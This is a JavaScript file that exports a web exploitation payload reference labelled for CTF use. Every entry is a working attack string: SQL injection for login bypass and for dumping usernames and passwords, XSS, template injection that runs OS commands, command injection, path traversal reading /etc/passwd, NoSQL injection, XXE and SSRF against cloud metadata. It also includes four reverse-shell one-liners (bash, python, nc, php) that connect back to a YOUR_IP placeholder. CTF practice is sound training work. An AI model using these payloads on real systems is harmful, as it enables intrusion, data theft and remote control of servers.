/* CTF Master — web exploitation payload reference (authorized CTF use only) */
(function (root) {
  'use strict';
  root.CTFPayloads = {
    'SQL Injection - Auth Bypass': [
      "admin' -- -", "admin'#", "' OR '1'='1", "' OR 1=1-- -", "' OR 1=1#",
      "admin') OR ('1'='1", "' OR ''='", "\" OR \"\"=\"", "' OR 1=1 LIMIT 1 #"
    ],
    'SQL Injection - UNION': [
      "' UNION SELECT NULL-- -", "' UNION SELECT NULL,NULL-- -",
      "' UNION SELECT NULL,NULL,NULL-- -", "' UNION SELECT table_name,NULL FROM information_schema.tables-- -",
      "' UNION SELECT column_name,NULL FROM information_schema.columns WHERE table_name='users'-- -",
      "' UNION SELECT username,password FROM users-- -",
      "1 UNION SELECT group_concat(table_name),2 FROM information_schema.tables WHERE table_schema=database()-- -"
    ],
    'SQL Injection - Blind / Time-based': [
      "' AND SLEEP(5)-- -", "' AND (SELECT SLEEP(5) FROM users LIMIT 1)-- -",
      "' AND SUBSTRING((SELECT password FROM users LIMIT 1),1,1)='a'-- -",
      "1' AND (SELECT CASE WHEN (1=1) THEN SLEEP(5) ELSE SLEEP(0) END)-- -",
      "'; WAITFOR DELAY '0:0:5'--", "' AND 1=(SELECT 1 FROM PG_SLEEP(5))--"
    ],
    'XSS': [
      "<script>alert(1)</script>",
      "<img src=x onerror=alert(1)>",
      "<svg onload=alert(1)>",
      "<body onload=alert(1)>",
      "\"><script>alert(1)</script>",
      "'-alert(1)-'",
      "<details open ontoggle=alert(1)>",
      "<iframe srcdoc='<script>alert(1)</script>'>",
      "javascript:alert(1)",
      "<a href=\"javascript:alert(1)\">x</a>"
    ],
    'SSTI (Template Injection)': [
      "{{7*7}}", "${7*7}", "<%= 7*7 %>", "#{7*7}", "{7*7}",
      "{{config}}",
      "{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}",
      "{{ ''.__class__.__mro__[1].__subclasses__() }}",
      "${T(java.lang.Runtime).getRuntime().exec('id')}",
      "{{ getFlag() }}", "{% debug %}"
    ],
    'Command Injection': [
      "; id", "| id", "$(id)", "`id`", "& id &", "\nid\n",
      "; cat /flag.txt", "|| cat /flag* ;", "%0acat%20/flag.txt",
      "; ls -la / ;", "$(cat${IFS}/etc/passwd)", "cat</flag.txt", "{cat,/flag*}"
    ],
    'Path Traversal / LFI': [
      "../", "../../", "../../../etc/passwd", "..\\..\\..\\windows\\win.ini",
      "....//....//....//etc/passwd", "..%2f..%2f..%2fetc/passwd", "%2e%2e%2f",
      "/etc/passwd",
      "php://filter/convert.base64-encode/resource=index.php",
      "php://filter/convert.base64-encode/resource=/flag",
      "file:///etc/passwd",
      "/proc/self/environ", "/proc/self/cmdline", "/var/log/apache2/access.log"
    ],
    'NoSQL Injection': [
      "{\"$ne\": null}", "{\"$gt\": \"\"}", "{\"$regex\": \".*\"}",
      "?username=admin&password[$ne]=x", "[$ne]=1",
      "{\"$where\": \"sleep(5000)\"}", "admin'||''||'", "?[$where]=1==1"
    ],
    'XXE': [
      "<?xml version='1.0'?><!DOCTYPE root [<!ENTITY xxe SYSTEM 'file:///etc/passwd'>]><root>&xxe;</root>",
      "<?xml version='1.0'?><!DOCTYPE r [<!ENTITY xxe SYSTEM 'php://filter/convert.base64-encode/resource=/flag'>]><r>&xxe;</r>",
      "<!DOCTYPE foo [<!ENTITY xxe SYSTEM 'http://YOUR_IP:8000/xxe'>]>",
      "<!ENTITY % file SYSTEM 'file:///flag'><!ENTITY % dtd SYSTEM 'http://YOUR_IP/evil.dtd'>%dtd;"
    ],
    'SSRF': [
      "http://127.0.0.1/", "http://localhost:8080/", "http://[::1]/",
      "http://0.0.0.0/", "http://169.254.169.254/latest/meta-data/",
      "file:///etc/passwd", "gopher://127.0.0.1:6379/_INFO",
      "http://internal-admin.local/", "http://2130706433/"
    ],
    'Reverse Shells (replace YOUR_IP/PORT)': [
      "bash -i >& /dev/tcp/YOUR_IP/PORT 0>&1",
      "python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"YOUR_IP\",PORT));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);import pty; pty.spawn(\"bash\")'",
      "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc YOUR_IP PORT >/tmp/f",
      "php -r '$sock=fsockopen(\"YOUR_IP\",PORT);exec(\"/bin/sh -i <&3 >&3 2>&3\");'"
    ]
  };
})(typeof window !== 'undefined' ? window : globalThis);
